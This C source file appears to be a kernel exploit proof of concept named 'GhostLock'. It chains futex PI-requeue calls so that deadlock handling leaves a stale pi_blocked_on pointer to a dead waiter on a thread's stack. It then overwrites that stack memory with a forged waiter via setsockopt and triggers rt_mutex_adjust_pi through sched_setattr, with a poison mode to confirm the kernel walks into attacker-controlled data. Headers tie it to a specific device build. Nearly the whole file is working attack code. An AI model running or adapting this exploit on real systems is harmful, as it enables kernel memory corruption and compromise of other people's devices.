/* Full GhostLock stamp+trigger chain, with a poison probe to prove landing.
 *
 * Order of operations (all measured/validated on this kernel):
 *
 *   1. T: LOCK_PI(inner)                      -- T owns `inner`
 *   2. O: LOCK_PI(target), then LOCK_PI(inner) -- O blocks on T, cycle exists
 *   3. T: WAIT_REQUEUE_PI(park, target, timeout)
 *   4. main: CMP_REQUEUE_PI -> deadlock detection walks the cycle, returns
 *      -EDEADLK, and remove_waiter() clears the *wrong* pi_blocked_on, leaving
 *      T->pi_blocked_on pointing at the rt_mutex_waiter on T's own stack.
 *   5. T's futex times out (errno 110) -> T returns to userspace WITHOUT the
 *      kernel having cleared pi_blocked_on.  The dead waiter is still on T's
 *      stack; a setsockopt() from T now overwrites it in place.
 *   6. main: sched_setattr(T, nice) -> rt_mutex_adjust_pi(T) reads the stale
 *      pointer and walks into the stamped data.
 *
 * The poison run names an unmapped lock so that a landing is unmistakable.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#include "stamp.h"
#include "target_hma_al00.h"

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif
#define SYS_sched_setattr 274

struct sched_attr_local {
    uint32_t size, sched_policy;
    uint64_t sched_flags;
    int32_t sched_nice;
    uint32_t sched_priority;
    uint64_t sched_runtime, sched_deadline, sched_period;
};

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target, *spare;
static volatile int g_tid, g_ready, g_stamped, g_futex_ret, g_futex_err;
static volatile int g_release;
static int g_fd;
static unsigned g_prio_off;
static uint64_t g_lockval;

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    long r = futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME,
                    0, &ts, target, 0);
    g_futex_ret = (int)r;
    g_futex_err = errno;

    /* Back in userspace, on the same stack that still holds the dead waiter. */
    uint8_t payload[CAR_MCAST_LEN_SAFE];
    struct fake_waiter fw = { .lock = g_lockval, .task = 0, .prio = 0,
                              .deadline = 0 };
    stamp_build(payload, &fw, g_prio_off);
    stamp_fire(g_fd, payload);
    g_stamped = 1;

    /* T must stay alive: sched_setattr() targets its tid, and the dangling
     * pi_blocked_on lives in its task_struct.  Exiting would also free the
     * stack we just stamped. */
    while (!g_release)
        sched_yield();
    return NULL;
}

static void *owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

static void trigger(int tid, int nice)
{
    struct sched_attr_local a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a;
    a.sched_policy = SCHED_NORMAL;
    a.sched_nice = nice;
    errno = 0;
    long r = syscall(SYS_sched_setattr, tid, &a, 0);
    printf("[ch] sched_setattr(%d, nice=%d) -> %ld errno=%d\n", tid, nice, r, errno);
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2; spare = inner + 3;
    *spare = 0;

    g_fd = stamp_open();
    g_prio_off = CAR_MCAST_PRIO_OFF;
    if (argc > 1) g_prio_off = (unsigned)strtoul(argv[1], NULL, 0);
    printf("[ch] build constants: prio_off=%#x lock_off=%#x task_off=%#x\n",
           CAR_MCAST_PRIO_OFF, CAR_MCAST_LOCK_OFF, CAR_MCAST_TASK_OFF);

    /* poison by default; "safe" keeps a real free lock */
    g_lockval = 0xdead0000dead0000ULL;
    if (argc > 2 && !strcmp(argv[2], "safe"))
        g_lockval = (uint64_t)(uintptr_t)spare;
    printf("[ch] prio_off=%#x lock=%#llx\n", g_prio_off,
           (unsigned long long)g_lockval);
    /* Report exactly which payload byte the lock lands in, so the crash
     * address can be matched against it instead of assumed. */
    printf("[ch] => lock lands at payload index %#lx\n",
           (unsigned long)g_prio_off + (WAITER_PRIO_OFF - WAITER_LOCK_OFF));

    pthread_t T, o;
    pthread_create(&T, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    pthread_create(&o, NULL, owner, NULL);
    usleep(40000);

    errno = 0;
    long r = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[ch] deadlock requeue=%ld errno=%d\n", r, errno);

    for (int i = 0; i < 400 && !g_stamped; i++)
        usleep(5000);
    printf("[ch] T futex ret=%d errno=%d stamped=%d\n",
           g_futex_ret, g_futex_err, g_stamped);

    if (!g_stamped) {
        printf("[ch] no stamp issued; aborting\n");
        return 0;
    }

    trigger(g_tid, 19);
    trigger(g_tid, 18);
    printf("[ch] survived the walk\n");
    g_release = 1;
    return 0;
}
